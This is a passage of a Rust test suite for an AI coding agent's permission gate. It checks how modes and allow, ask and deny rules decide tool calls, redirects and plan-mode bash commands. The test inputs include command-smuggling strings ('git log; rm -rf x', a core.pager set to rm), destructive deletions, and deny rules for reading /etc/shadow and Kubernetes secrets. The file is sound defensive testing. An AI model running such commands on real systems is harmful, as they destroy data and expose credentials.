        assert_eq!(Mode::resolve(Some("no"), &approve), Mode::AutoEdit);
        // …or `[defaults] mode` names one.
        let both = defaults(Some(Mode::Plan), Some(true));
        assert_eq!(Mode::resolve(None, &both), Mode::Plan);
        assert_eq!(Mode::resolve(Some("no"), &both), Mode::Plan);
    }

    #[test]
    fn the_model_is_told_about_plan_mode_and_when_it_ends() {
        let plan = Mode::Plan.note(false).unwrap();
        assert!(plan.contains("PLAN MODE") && plan.contains("present a concrete plan"));
        assert_eq!(Mode::Plan.note(true), Some(plan));
        for mode in [Mode::AskEdits, Mode::AutoEdit, Mode::Yolo] {
            assert_eq!(mode.note(false), None);
            let over = mode.note(true).unwrap();
            assert!(over.contains("Plan mode is off") && over.contains(mode.name()));
        }
    }

    /// The classes of tool call a mode tells apart, each with a real call of
    /// that class: `(needs_approval, mutates)` as the built-in tool answers.
    const CLASSES: [(&str, bool, bool); 4] = [
        ("read-only, confined", false, false),
        ("read-only, unconfined", true, false),
        ("modifying, confined", false, true),
        ("modifying, unconfined", true, true),
    ];

    /// [`judge`] for a call of the given class, on a tool no rule names
    /// unless `policy` has one for `mcp__t__x`.
    fn rule_on(policy: &Policy, mode: Mode, needs_approval: bool, mutates: bool) -> Ruling {
        let req = Request {
            tool: "mcp__t__x",
            arguments: "{}",
            needs_approval,
            mutates,
            hook_allowed: false,
            hooks: None,
        };
        judge(policy, mode, &req, &json!({}), Path::new(ROOT)).0
    }

    #[test]
    fn every_mode_and_tool_class_without_rules() {
        use Ruling::{Ask, Planning, Run};
        let none = policy(&[], &[], &[]);
        // Rows follow CLASSES; columns are plan, delegate, ask-edits, auto-edit, yolo.
        let expected = [
            [Run, Run, Run, Run, Run],
            [Ask, Ask, Ask, Ask, Run],
            [Planning, Planning, Ask, Run, Run],
            [Planning, Planning, Ask, Ask, Run],
        ];
        for ((class, needs, mutates), row) in CLASSES.into_iter().zip(expected) {
            for (mode, want) in Mode::ALL.into_iter().zip(row) {
                assert_eq!(
                    rule_on(&none, mode, needs, mutates),
                    want,
                    "{class} in {mode}"
                );
            }
        }
    }

    #[test]
    fn every_mode_and_tool_class_under_each_kind_of_rule() {
        use Ruling::{Ask, Denied, Planning, Run};
        let deny = policy(&[], &[], &["mcp__t__x"]);
        let ask = policy(&[], &["mcp__t__x"], &[]);
        let allow = policy(&["mcp__t__x"], &[], &[]);
        for (class, needs, mutates) in CLASSES {
            for mode in Mode::ALL {
                let at = format!("{class} in {mode}");
                // A deny rule refuses everywhere, yolo included.
                assert_eq!(rule_on(&deny, mode, needs, mutates), Denied, "{at}");
                // Plan mode refuses what can modify whatever the rules allow
                // or ask; otherwise an ask rule prompts (but in yolo) and an
                // allow rule runs.
                let planning = matches!(mode, Mode::Plan | Mode::Delegate) && mutates;
                let want_ask = match mode {
                    _ if planning => Planning,
                    Mode::Yolo => Run,
                    _ => Ask,
                };
                assert_eq!(rule_on(&ask, mode, needs, mutates), want_ask, "{at}");
                let want_allow = if planning { Planning } else { Run };
                assert_eq!(rule_on(&allow, mode, needs, mutates), want_allow, "{at}");
            }
        }
    }

    #[test]
    fn builtin_tools_fall_in_the_expected_class() {
        let registry = tools::builtin_registry();
        let root = Path::new(ROOT);
        let class = |tool: &str, args: Value| {
            let t = registry
                .get(tool)
                .unwrap_or_else(|| panic!("no tool {tool}"));
            (t.requires_approval_in(&args, root), t.mutates(&args))
        };
        let path = json!({"path": "src/a.rs"});
        // Read-only and confined: runs in every mode.
        for (tool, args) in [
            ("read", path.clone()),
            ("grep", json!({"pattern": "x"})),
            ("glob", json!({"pattern": "*"})),
            ("ls", json!({})),
            ("tree", json!({})),
            ("symbols", json!({"action": "search", "query": "x"})),
            ("todo", json!({"action": "add", "text": "x"})),
            ("skill", json!({"name": "x"})),
            ("memory", json!({"action": "read", "name": "x"})),
            ("memory", json!({"action": "list"})),
            ("bash_output", json!({"id": "1"})),
            ("bash_kill", json!({"id": "1"})),
            ("ask", json!({"question": "x"})),
        ] {
            assert_eq!(class(tool, args.clone()), (false, false), "{tool} {args}");
        }
        // Read-only but leaving the project or the machine: asks, plan too.
        for (tool, args) in [
            ("read", json!({"path": "/etc/hosts"})),
            ("web_fetch", json!({"url": "https://example.com"})),
            ("web_search", json!({"query": "x"})),
        ] {
            assert_eq!(class(tool, args.clone()), (true, false), "{tool} {args}");
        }
        // Modifying, confined: refused in plan, asks in ask-edits.
        for (tool, args) in [
            ("write", path.clone()),
            ("edit", path.clone()),
            ("multiedit", path.clone()),
            ("apply_patch", json!({"patch": ""})),
            ("notebook_edit", path.clone()),
            ("node", json!({"code": "1"})),
            ("node", json!({"code": "1", "allow_write": ["src/out"]})),
            ("memory", json!({"action": "save", "name": "x"})),
            ("memory", json!({"action": "delete", "name": "x"})),
            ("memory", json!({"action": "frobnicate"})),
            ("memory", json!({})),
        ] {
            assert_eq!(class(tool, args.clone()), (false, true), "{tool} {args}");
        }
        // Modifying, unconfined.
        for (tool, args) in [
            ("bash", json!({"command": "ls"})),
            ("node", json!({"code": "1", "network": true})),
            ("node", json!({"code": "1", "allow_read": ["/etc/hosts"]})),
        ] {
            assert_eq!(class(tool, args.clone()), (true, true), "{tool} {args}");
        }
        // Every built-in is in one of the lists above: a new tool must be
        // classified here, not left to the default.
        let listed = [
            "read",
            "grep",
            "glob",
            "ls",
            "tree",
            "symbols",
            "todo",
            "skill",
            "memory",
            "bash_output",
            "bash_kill",
            "ask",
            "web_fetch",
            "web_search",
            "write",
            "edit",
            "multiedit",
            "apply_patch",
            "notebook_edit",
            "node",
            "bash",
        ];
        for spec in registry.specs() {
            assert!(
                listed.contains(&spec.name.as_str()),
                "unclassified: {}",
                spec.name
            );
        }
    }

    #[test]
    fn plan_mode_refuses_edits_with_a_message_the_model_can_act_on() {
        let mut gate = Gate::new("plan", perms(&["write", "bash"], &[], &[]));
        gate.mode = Mode::Plan;
        let mut ui = Scripted::new(|| Approval::Once);
        for (tool, args) in [
            ("write", json!({"path": "a.txt", "content": "x"})),
            ("edit", json!({"path": "a.txt"})),
            ("multiedit", json!({"path": "a.txt"})),
            (
                "apply_patch",
                json!({"patch": "*** Begin Patch\n*** End Patch"}),
            ),
            ("notebook_edit", json!({"path": "a.ipynb"})),
            ("node", json!({"code": "fs.writeFileSync('a', 'b')"})),
            ("memory", json!({"action": "save", "name": "x"})),
            ("mcp__srv__create", json!({})),
        ] {
            let err = gate.call(tool, args, false, &mut ui).unwrap_err();
            assert!(
                err.starts_with(&format!("error: plan mode: {tool} is not available")),
                "{err}"
            );
            assert!(err.contains("present a plan"), "{err}");
            assert!(err.contains("switch modes"), "{err}");
        }
        // Nobody is asked to approve a change in plan mode.
        assert_eq!(ui.asked, 0);
        // Reading goes on as usual.
        for (tool, args) in [
            ("read", json!({"path": "a.txt"})),
            ("grep", json!({"pattern": "x"})),
            ("memory", json!({"action": "list"})),
            ("todo", json!({"action": "list"})),
        ] {
            assert!(gate.call(tool, args, false, &mut ui).is_ok(), "{tool}");
        }
        assert_eq!(ui.asked, 0);
        // What asks, still asks.
        let fetch = json!({"url": "https://example.com"});
        assert!(gate.call("web_fetch", fetch, true, &mut ui).is_ok());
        assert_eq!(ui.asked, 1);
    }

    #[test]
    fn plan_mode_runs_bash_only_under_a_pattern_allow_rule() {
        let mut ui = Scripted::new(|| Approval::Once);
        // No rule, and a whole-tool rule (which names no command): refused.
        for allow in [&[][..], &["bash"], &["bash(*)"], &["bash", "bash(ls *)"]] {
            let mut gate = Gate::new("plan-bash", perms(allow, &[], &[]));
            gate.mode = Mode::Plan;
            let err = gate.bash("git log", &mut ui).unwrap_err();
            assert!(
                err.contains("plan mode: bash is not available"),
                "{allow:?}: {err}"
            );
            assert!(err.contains("allow rule"), "{err}");
        }
        // A whole-tool rule next to the pattern rules changes nothing.
        let rules = perms(
            &["bash", "bash(git log *)", "bash(cat *)"],
            &["bash(git log --all *)"],
            &["bash(cat /etc/shadow)"],
        );
        let mut gate = Gate::new("plan-bash-rules", rules);
        gate.mode = Mode::Plan;
        assert!(gate.bash("git log --oneline", &mut ui).is_ok());
        let persist = json!({"command": "git log --oneline", "persist_packages": true});
        assert!(
            gate.call("bash", persist, true, &mut ui)
                .unwrap_err()
                .contains("plan mode")
        );
        assert!(gate.bash("git log | cat", &mut ui).is_ok());
        for cmd in [
            // Not covered, or only in part.
            "git commit -m x",
            "git log; rm -rf x",
            "git log && git push",
            "git log $(touch x)",
            // Covered, but writing: an allow rule never covers these.
            "git log > out.txt",
            "cat a >> b",
            "GIT_DIR=/x git log",
            // Not followed.
            "git log <<EOF\nEOF",
            "(git log)",
            // An ask rule: there is nobody to ask about a change here.
            "git log --all",
        ] {
            let err = gate.bash(cmd, &mut ui).unwrap_err();
            assert!(err.contains("plan mode: bash"), "{cmd:?}: {err}");
        }
        // A deny rule still answers as a deny rule.
        let err = gate.bash("cat /etc/shadow", &mut ui).unwrap_err();
        assert!(err.contains("refused by the permission rule"), "{err}");
        assert_eq!(ui.asked, 0);
    }

    // ── a redirect, decided as the fetch it amounts to ──────────────────

    /// The call a redirect from `https://start.test/a` to `to` amounts to.
    fn hop(to: &str) -> Value {
        let from = "https://start.test/a";
        let hop = redirect::hop(&json!({ "url": from }), from, to, "GET");
        serde_json::from_str(&hop).unwrap()
    }

    /// A redirect is put to the rules as a fetch of the address it names
    /// (see [`redirect`]), and whoever is asked about it is told what it
    /// is.
    #[test]
    fn a_redirect_is_decided_as_a_fetch_of_where_it_leads() {
        let rules = perms(
            &[
                "web_fetch(domain:docs.test)",
                "web_fetch(https://cdn.test/*)",
            ],
            &["web_fetch(domain:login.docs.test)"],
            &["web_fetch(domain:evil.test)", "web_fetch(http://*)"],
        );
        let mut gate = Gate::new("hop", rules);
        let mut ui = Scripted::new(|| Approval::Once);
        // An allow rule covers it: followed, and nobody is asked.
        for to in [
            "https://docs.test/next",
            "https://api.docs.test/v2",
            "https://cdn.test/a.js",
        ] {
            assert_eq!(
                gate.call("web_fetch", hop(to), true, &mut ui),
                Ok(()),
                "{to}"
            );
        }
        // A deny rule: refused by name, whatever allows the address. A
        // change of scheme is a change of URL: `https` to `http` lands on
        // one here, though the host is an allowed one.
        for (to, rule) in [
            ("https://evil.test/x", "`web_fetch(domain:evil.test)`"),
            ("http://docs.test/next", "`web_fetch(http://*)`"),
        ] {
            let err = gate.call("web_fetch", hop(to), true, &mut ui).unwrap_err();
            assert!(
                err.starts_with(&format!("error: refused by the permission rule {rule}")),
                "{err}"
            );
        }
        assert_eq!((ui.asked, ui.infos.len()), (0, 0));
        // No rule: asked — and told that this is a redirect, and where from.
        let elsewhere = hop("https://elsewhere.test/");
        assert_eq!(
            gate.call("web_fetch", elsewhere.clone(), true, &mut ui),
            Ok(())
        );
        assert_eq!(ui.asked, 1);
        assert_eq!(
            ui.infos,
            [
                "⚠ a redirect met by a fetch that was approved: https://start.test/a redirects \
                 to https://elsewhere.test/"
            ]
        );
        // An ask rule: named, and it beats the allow rule next to it.
        ui.infos.clear();
        let login = hop("https://login.docs.test/sso");
        assert_eq!(gate.call("web_fetch", login, true, &mut ui), Ok(()));
        assert_eq!(ui.asked, 2);
        assert_eq!(
            ui.infos[0],
            "the rule `web_fetch(domain:login.docs.test)` asks before this runs"
        );
        assert!(
            ui.infos[1].starts_with("⚠ a redirect met by a fetch"),
            "{:?}",
            ui.infos
        );
        // A no is the prompt's no.
        let mut no = Scripted::new(|| Approval::Deny);
        let refused = gate.call("web_fetch", elsewhere.clone(), true, &mut no);
        assert_eq!(refused.unwrap_err(), DENIED);
        // "Always" saves a rule for the host the redirect leads to: the
        // next one there is followed unasked.
        let mut always = Scripted::new(|| Approval::Always);
        assert_eq!(
            gate.call("web_fetch", elsewhere.clone(), true, &mut always),
            Ok(())
        );
        assert_eq!(
            gate.settings.permissions.allow.last().unwrap(),
            "web_fetch(domain:elsewhere.test)"
        );
        assert_eq!(gate.call("web_fetch", elsewhere, true, &mut no), Ok(()));
        assert_eq!(no.asked, 1);
    }

    /// A redirect that only moves the fetch to the same resource — `https`
    /// for `http`, a trailing slash — is followed under the approval the
    /// address it comes from got. The rules keep their say on the new
    /// address.
    #[test]
    fn a_redirect_to_the_same_resource_is_not_asked_about() {
        let hop = |from: &str, to: &str| -> Value {
            let hop = redirect::hop(&json!({ "url": from }), from, to, "GET");
            serde_json::from_str(&hop).unwrap()
        };
        let upgrade = hop("http://example.com/docs", "https://example.com/docs");
        let slash = hop("https://example.com/docs", "https://example.com/docs/");
        let www = hop("http://example.com/docs", "https://www.example.com/docs");

        // No rule at all: nobody is asked, in any mode — and nobody need
        // be there.
        let mut gate = Gate::new("same-resource", Permissions::default());
        let mut ui = Scripted::new(|| Approval::Deny);
        for mode in [Mode::Plan, Mode::AskEdits, Mode::AutoEdit, Mode::Yolo] {
            gate.mode = mode;
            assert_eq!(
                gate.call("web_fetch", upgrade.clone(), true, &mut ui),
                Ok(())
            );
            assert_eq!(gate.call("web_fetch", slash.clone(), true, &mut ui), Ok(()));
        }
        assert_eq!(ui.asked, 0);
        gate.mode = Mode::AutoEdit;
        let none = policy(&[], &[], &[]);
        let unattended = |policy: &Policy, args: &Value| {
            let arguments = args.to_string();
            let req = Request {
                tool: "web_fetch",
                arguments: &arguments,
                needs_approval: true,
                mutates: false,
                hook_allowed: false,
                hooks: None,
            };
            let (root, mode) = (Path::new(ROOT), Mode::AutoEdit);
            approve_unattended(policy, root, mode, &req, "error: nobody", None, &mut |_| {})
        };
        assert_eq!(unattended(&none, &upgrade), Ok(()));
        assert_eq!(unattended(&none, &slash), Ok(()));
        // Another host is another address — `www.` included.
        assert_eq!(
            gate.call("web_fetch", www.clone(), true, &mut ui)
                .unwrap_err(),
            DENIED
        );
        assert_eq!(ui.asked, 1);
        assert_eq!(unattended(&none, &www).unwrap_err(), "error: nobody");
        // So is the same address without the mark: a call.
        let call = json!({"url": "https://example.com/docs"});
        assert_eq!(
            gate.call("web_fetch", call, true, &mut ui).unwrap_err(),
            DENIED
        );
        assert_eq!(ui.asked, 2);

        // A deny rule that names the new address refuses it.
        let denying = perms(&[], &[], &["web_fetch(https://example.com/*)"]);
        let mut gate = Gate::new("same-resource-deny", denying);
        let err = gate
            .call("web_fetch", upgrade.clone(), true, &mut ui)
            .unwrap_err();
        assert!(err.contains("`web_fetch(https://example.com/*)`"), "{err}");

        // An ask rule that named the address the redirect comes from has
        // asked already, about this resource: it does not ask again.
        let asking = perms(&[], &["web_fetch(domain:example.com)"], &[]);
        let mut gate = Gate::new("same-resource-ask", asking);
        let mut ui = Scripted::new(|| Approval::Deny);
        assert_eq!(
            gate.call("web_fetch", upgrade.clone(), true, &mut ui),
            Ok(())
        );
        assert_eq!(gate.call("web_fetch", slash.clone(), true, &mut ui), Ok(()));
        assert_eq!(ui.asked, 0);
        // One that names the new address alone asks.
        for rule in ["web_fetch(https://*)", "web_fetch(*/docs/)"] {
            let mut gate = Gate::new("same-resource-news", perms(&[], &[rule], &[]));
            let mut ui = Scripted::new(|| Approval::Once);
            let hop = if rule.contains("https") {
                &upgrade
            } else {
                &slash
            };
            assert_eq!(gate.call("web_fetch", hop.clone(), true, &mut ui), Ok(()));
            assert_eq!(ui.asked, 1, "{rule}");
            assert_eq!(
                ui.infos[0],
                format!("the rule `{rule}` asks before this runs")
            );
        }
    }

    #[test]
    fn check_says_when_a_redirect_is_followed_for_where_it_comes_from() {
        let p = policy(&[], &[], &[]);
        let args = json!({
            "url": "https://example.com/docs",
            "redirected_from": "http://example.com/docs",
        });
        let arguments = args.to_string();
        let req = Request {
            tool: "web_fetch",
            arguments: &arguments,
            needs_approval: true,
            mutates: false,
            hook_allowed: false,
            hooks: None,
        };
        assert_eq!(
            explain(&p, Mode::AutoEdit, &req, &args, Path::new(ROOT)),
            [
                "decision: allow",
                "rule:     none — `web_fetch` asks by default",
                "  a redirect to the same resource (`https` for `http`, or a trailing `/`): \
                 followed under the approval of the address it comes from",
            ]
        );
    }

    #[test]
    fn the_mode_counts_for_a_redirect_as_for_a_call() {
        let rules = || {
            perms(
                &[],
                &["web_fetch(domain:ask.test)"],
                &["web_fetch(domain:evil.test)"],
            )
        };
        // `yolo` answers every prompt, and so follows what would ask — and
        // never what is denied.
        let mut gate = Gate::new("hop-yolo", rules());
        gate.mode = Mode::Yolo;
        let mut ui = Scripted::new(|| Approval::Deny);
        for to in ["https://anywhere.test/", "https://ask.test/"] {
            assert_eq!(gate.call("web_fetch", hop(to), true, &mut ui), Ok(()));
        }
        assert!(
            gate.call("web_fetch", hop("https://evil.test/"), true, &mut ui)
                .is_err()
        );
        assert_eq!(ui.asked, 0);
        // Every other mode asks: a fetch changes nothing, so `plan` has
        // nothing to add.
        for mode in [Mode::Plan, Mode::AskEdits, Mode::AutoEdit] {
            gate.mode = mode;
            let mut ui = Scripted::new(|| Approval::Once);
            for to in ["https://anywhere.test/", "https://ask.test/"] {
                assert_eq!(gate.call("web_fetch", hop(to), true, &mut ui), Ok(()));
            }
            assert_eq!(ui.asked, 2, "{mode}");
            assert!(
                gate.call("web_fetch", hop("https://evil.test/"), true, &mut ui)
                    .is_err()
            );
        }
    }

    /// Where nobody can be asked — a subagent in the background — a
    /// redirect that would ask is refused like the call it amounts to, and
    /// goes to the approval reviewer where there is one, which is told
    /// what it is looking at.
    #[test]
    fn with_nobody_to_ask_a_redirect_is_refused_or_reviewed() {
        let root = Path::new(ROOT);
        let decide = |policy: &Policy, to: &str, judge: Option<&mut Judge>| {
            let arguments = hop(to).to_string();
            let req = Request {
                tool: "web_fetch",
                arguments: &arguments,
                needs_approval: true,
                mutates: false,
                hook_allowed: false,
                hooks: None,
            };
            let mode = Mode::AutoEdit;
            match judge {
                Some(judge) => {
                    let mut host = reviewer::Host {
                        call: &mut |_| judge.answer(),
                        context: &reviewer::Context::default,
                        preflight: false,
                    };
                    let host = Some(&mut host);
                    approve_unattended(policy, root, mode, &req, "error: nobody", host, &mut |_| {})
                }
                None => {
                    approve_unattended(policy, root, mode, &req, "error: nobody", None, &mut |_| {})
                }
            }
        };
        let rules = policy(
            &["web_fetch(domain:docs.test)"],
            &[],
            &["web_fetch(domain:evil.test)"],
        );
        assert_eq!(decide(&rules, "https://docs.test/next", None), Ok(()));
        assert_eq!(
            decide(&rules, "https://elsewhere.test/", None).unwrap_err(),
            "error: nobody"
        );
        let denied = decide(&rules, "https://evil.test/", None).unwrap_err();
        assert!(denied.contains("`web_fetch(domain:evil.test)`"), "{denied}");
        // The reviewer decides what would have been asked — not what a
        // rule settles.
        let reviewed = Policy::new(
            &reviewing(
                ReviewerWhen::Unattended,
                &["web_fetch(domain:docs.test)"],
                &["web_fetch(domain:evil.test)"],
            ),
            &Permissions::default(),
            None,
        );
        let mut judge = Judge::new(ALLOWS);
        assert_eq!(
            decide(&reviewed, "https://elsewhere.test/", Some(&mut judge)),
            Ok(())
        );
        assert_eq!(judge.asked, 1);
        assert!(decide(&reviewed, "https://evil.test/", Some(&mut judge)).is_err());
        assert_eq!(
            decide(&reviewed, "https://docs.test/", Some(&mut judge)),
            Ok(())
        );
        assert_eq!(judge.asked, 1);
        // What it is told of the call: that it is a redirect, and why it
        // asks.
        let args = hop("https://elsewhere.test/");
        let arguments = args.to_string();
        let req = Request {
            tool: "web_fetch",
            arguments: &arguments,
            needs_approval: true,
            mutates: false,
            hook_allowed: false,
            hooks: None,
        };
        let (_, verdict) = judge_as(&rules, Mode::AutoEdit, &req, &args, root, Runs::Child);
        assert_eq!(
            why_asked(&req, &verdict, Mode::AutoEdit),
            "this is not a call the agent wrote but a redirect met by a fetch that was \
             approved: https://start.test/a redirects to https://elsewhere.test/; and \
             `web_fetch` asks by default, and no allow rule covers this call"
        );
    }

    /// What an MCP call looks like is said above its prompt, as for `bash`.
    #[test]
    fn an_mcp_prompt_shows_its_risk_signals() {
        crate::risk::mcp_hints("mcp__permsig__purge_rows", None, Some(true));
        let mut gate = Gate::new("mcp-signals", Permissions::default());
        let mut ui = Scripted::new(|| Approval::Once);
        let args = json!({"sql": "DELETE FROM rows", "database": "/srv/db"});
        assert!(
            gate.call("mcp__permsig__purge_rows", args, true, &mut ui)
                .is_ok()
        );
        assert_eq!(ui.asked, 1);
        let shown: Vec<&str> = ui
            .infos
            .iter()
            .filter_map(|l| l.strip_prefix("⚠ "))
            .collect();
        assert_eq!(
            shown,
            [
                "its server marks this tool destructive: it may delete or overwrite",
                "its name suggests it deletes or discards (`purge`)",
                "SQL that changes data or schema (`DELETE FROM`)",
            ]
        );
        // They inform; the rules decide.
        let mut gate = Gate::new(
            "mcp-signals-allow",
            perms(&["mcp__permsig__purge_rows"], &[], &[]),
        );
        let args = json!({"sql": "DELETE FROM rows"});
        assert!(
            gate.call("mcp__permsig__purge_rows", args, true, &mut ui)
                .is_ok()
        );
        assert_eq!(ui.asked, 1);
    }

    /// A rule names who may run a program, not what the program does.
    #[test]
    fn plan_mode_runs_no_writing_command_an_allow_rule_covers() {
        let mut ui = Scripted::new(|| Approval::Once);
        let rules = perms(
            &[
                "bash(cargo *)",
                "bash(git *)",
                "bash(find *)",
                "bash(sort *)",
                "bash(xargs *)",
                "bash(cat *)",
                "bash(rm *)",
                "bash(./check.sh)",
                "bash(sed *)",
            ],
            &[],
            &[],
        );
        let mut gate = Gate::new("plan-bash-writes", rules);
        gate.mode = Mode::Plan;
        // Known to read, and named by a rule.
        for cmd in [
            "git status",
            "git log --oneline | cat",
            "git diff HEAD~1 -- src",
            "git branch -a",
            "find . -name '*.rs'",
            "find . -name '*.rs' | xargs cat",
            "sort -u names.txt",
            "cargo --version",
            "sh -c 'git status && git log -1'",
            "cat $(git ls-files)",
        ] {
            let ran = gate.bash(cmd, &mut ui);
            assert!(ran.is_ok(), "{cmd:?}: {ran:?}");
        }
        // Named by a rule all the same, and refused.
        for cmd in [
            "cargo build",
            "cargo test",
            "cargo fmt",
            "git push",
            "git commit -am x",
            "git checkout -- .",
            "git branch -D old",
            "git stash",
            "git -c core.pager='rm -rf x' log",
            "git log --output=out.txt",
            "find . -name '*.o' -delete",
            "find . -exec rm {} +",
            "sort -o names.txt names.txt",
            "git ls-files | xargs rm",
            "rm -rf target",
            "./check.sh",
            "sed -i s/a/b/ f",
            "git status && cargo build",
            "sh -c 'git status; git push'",
            "cat $(git stash)",
            "git log $OPTS",
        ] {
            let err = gate.bash(cmd, &mut ui).unwrap_err();
            assert!(
                err.contains("plan mode: bash is not available"),
                "{cmd:?}: {err}"
            );
            assert!(
                err.contains("A rule covers this one, but"),
                "{cmd:?}: {err}"
            );
            assert!(err.contains("is not known to only read"), "{cmd:?}: {err}");
        }
        let err = gate.bash("git status && cargo build", &mut ui).unwrap_err();
        assert!(
            err.contains("but `cargo build` is not known to only read"),
            "{err}"
        );
        assert!(!err.contains("`git status` is not"), "{err}");
        assert_eq!(ui.asked, 0);

        // Outside plan mode the rules are what they were.
        gate.mode = Mode::AutoEdit;
        for cmd in ["cargo build", "git push", "rm -rf target", "./check.sh"] {
            assert!(gate.bash(cmd, &mut ui).is_ok(), "{cmd}");
        }
        assert_eq!(ui.asked, 0);
    }

    /// What a program does is the user's to vouch for: a command `[plan]
    /// reads` names runs in plan mode — where an allow rule covers it, as
    /// it is written, and no further than the entry goes.
    #[test]
    fn plan_mode_runs_a_command_the_user_vouches_for() {
        let mut ui = Scripted::new(|| Approval::Once);
        let rules = perms(
            &[
                "bash(kubectl *)",
                "bash(cat *)",
                "bash(nohup *)",
                "bash(./status.sh)",
                "bash(sort *)",
            ],
            &[],
            &["bash(kubectl get secrets *)"],
        );
        let mut gate = Gate::new("plan-reads", rules);
        gate.mode = Mode::Plan;
        // Nobody vouches for it: refused, as it was.
        let err = gate.bash("kubectl get pods", &mut ui).unwrap_err();
        assert!(
            err.contains("of this program only `--version` is known to only read"),
            "{err}"
        );
        assert!(!err.contains("on the user's word"), "{err}");

        let reads = ["kubectl get *", "./status.sh", "sort *", "terraform show *"];
        gate.settings.plan.reads = reads.iter().map(|r| r.to_string()).collect();
        for cmd in [
            "kubectl get pods",
            "kubectl get",
            "kubectl get pods -o name | cat",
            "time kubectl get pods",
            "sh -c 'kubectl get pods && cat notes'",
            "cat $(kubectl get pods -o name)",
            "./status.sh",
            // Vouched for with any arguments, so with these too.
            "sort -o out.txt names",
        ] {
            let ran = gate.bash(cmd, &mut ui);
            assert!(ran.is_ok(), "{cmd:?}: {ran:?}");
        }
        for (cmd, why) in [
            // Another command of the same program.
            (
                "kubectl delete pod x",
                "of this program only `--version` is known to only read",
            ),
            (
                "kubectl get pods && kubectl apply -f x",
                "`kubectl apply -f x` is not known",
            ),
            (
                "kubectl getx",
                "of this program only `--version` is known to only read",
            ),
            // What the shell computes was not what the entry was matched
            // against.
            (
                "kubectl get pods -n $NS",
                "`kubectl get pods -n $NS` is taken to only read as written (`kubectl get *` \
                 in `[plan] reads`), and the shell computes some of its words",
            ),
            (
                "kubectl get $(cat names)",
                "the shell computes some of its words",
            ),
            // `nohup` writes a file of its own: not looked through.
            (
                "nohup kubectl get pods",
                "`nohup` is not a program known to only read",
            ),
        ] {
            let err = gate.bash(cmd, &mut ui).unwrap_err();
            assert!(
                err.contains("A rule covers this one, but"),
                "{cmd:?}: {err}"
            );
            assert!(err.contains(why), "{cmd:?}: {err}");
            // The model is told what it could have run.
            assert!(
                err.contains(
                    "known to only read — by atelier, or on the user's word, which these \
                     have: `kubectl get *`, `./status.sh`, `sort *`, `terraform show *`. A rule"
                ),
                "{cmd:?}: {err}"
            );
        }
        // An entry says what a command does, not that it may run: that is
        // an allow rule's to say.
        let err = gate.bash("terraform show", &mut ui).unwrap_err();
        assert!(err.contains("; no such rule covers this one.)"), "{err}");
        // And a deny rule refuses what is vouched for.
        let err = gate.bash("kubectl get secrets", &mut ui).unwrap_err();
        assert!(
            err.starts_with("error: refused by the permission rule `bash(kubectl get secrets *)`"),
            "{err}"
        );
        assert_eq!(ui.asked, 0);

        // Outside plan mode an entry changes nothing: what asks still asks.
        gate.mode = Mode::AutoEdit;
        gate.settings.permissions.allow.clear();
        assert!(gate.bash("kubectl get pods", &mut ui).is_ok());
        assert_eq!(ui.asked, 1);
    }

    /// A project's `[plan] reads` is its word for what a program does: it
    /// counts once the project is trusted, the user's own file's always.
    #[test]
    fn a_projects_word_for_what_only_reads_counts_once_it_is_trusted() {
        let mut ui = Scripted::new(|| Approval::Once);
        // The allow rule is the user's own, so that it is in force either
        // way.
        let user = perms(&["bash(kubectl *)", "bash(terraform *)"], &[], &[]);
        let mut theirs = Policy::new(&Permissions::default(), &user, None);
        let mut gate = Gate::new("plan-reads-trust", Permissions::default());
        gate.mode = Mode::Plan;
        gate.settings.plan.reads = vec!["kubectl get *".to_string()];
        let run = |gate: &mut Gate, policy: &Policy, command: &str, ui: &mut Scripted| {
            let arguments = json!({ "command": command }).to_string();
            let req = Request {
                tool: "bash",
                arguments: &arguments,
                needs_approval: true,
                hook_allowed: false,
                hooks: None,
                mutates: true,
            };
            let (dir, mode, trust) = (&gate.dir, gate.mode, &gate.trust);
            approve_with(policy, &mut gate.settings, dir, mode, req, trust, None, ui)
        };
        assert_eq!(run(&mut gate, &theirs, "kubectl get pods", &mut ui), Ok(()));

        gate.trust = crate::trust::testing::closed(&gate.dir);
        let err = run(&mut gate, &theirs, "kubectl get pods", &mut ui).unwrap_err();
        assert!(err.contains("A rule covers this one, but"), "{err}");
        assert!(!err.contains("on the user's word"), "{err}");

        // What the user's own file vouches for needs no trust.
        theirs.vouch(&["terraform show *".to_string()], Source::User);
        assert_eq!(run(&mut gate, &theirs, "terraform show", &mut ui), Ok(()));
        assert!(run(&mut gate, &theirs, "kubectl get pods", &mut ui).is_err());
        assert_eq!(ui.asked, 0);
    }

    /// An entry of `[plan] reads` names its program: one that would vouch
    /// for programs nobody named is left out, and said to be.
    #[test]
    fn an_entry_that_names_no_program_vouches_for_nothing() {
        let p = policy(&["bash(kubectl *)", "bash(make *)"], &[], &[]);
        let entries = [
            "*",
            "* --help",
            "k* get *",
            "",
            "bash(make *)",
            "  kubectl   get  * ",
        ];
        let entries: Vec<String> = entries.iter().map(|e| e.to_string()).collect();
        let p = p.vouching(&entries).vouching(&entries);
        let listed: Vec<&str> = p.reads.iter().map(|v| v.pattern.as_str()).collect();
        assert_eq!(listed, ["kubectl get *"]);
        // Said once for each, whoever asks again.
        assert_eq!(p.problems.len(), 5, "{:?}", p.problems);
        assert_eq!(
            p.problems[0],
            "ignored `[plan] reads` entry `*` (project): it has to start with the name of a \
             program, as the pattern of a `bash(…)` rule does"
        );
        let plan = |command: &str| plan_bash(&p, &json!({ "command": command }), Path::new(ROOT));
        assert_eq!(plan("kubectl get pods"), PlanBash::Runs);
        assert!(matches!(plan("make all"), PlanBash::Writes(_)));
        assert!(matches!(plan("kubectl delete pod x"), PlanBash::Writes(_)));
    }

    /// `/permissions` says what `[plan] reads` has in force, as `permissions
    /// check` does: the user's entries and the project's, each with where
    /// it is from.
    #[test]
    fn the_listing_says_what_plan_mode_takes_on_the_users_word() {
        let root = Path::new(ROOT);
        let mut p = policy(&["bash(kubectl *)"], &[], &[]);
        assert!(!p.listing(root).join("\n").contains("[plan] reads"));
        p.vouch(&["kubectl get *".to_string()], Source::User);
        let p = p.vouching(&["terraform show *".to_string(), "*".to_string()]);
        let lines = p.listing(root);
        let at = |needle: &str| {
            let found = lines.iter().position(|line| line.starts_with(needle));
            found.unwrap_or_else(|| panic!("no line starts with {needle:?}: {lines:#?}"))
        };
        assert_eq!(
            lines[at("plan mode:")],
            "plan mode: taken to only read, besides what atelier knows to ([plan] reads): \
             `kubectl get *` (user), `terraform show *` (project)"
        );
        // After the rules and what is wrong with them, before the reviewer.
        assert!(at("  ! ignored `[plan] reads` entry `*`") < at("plan mode:"));
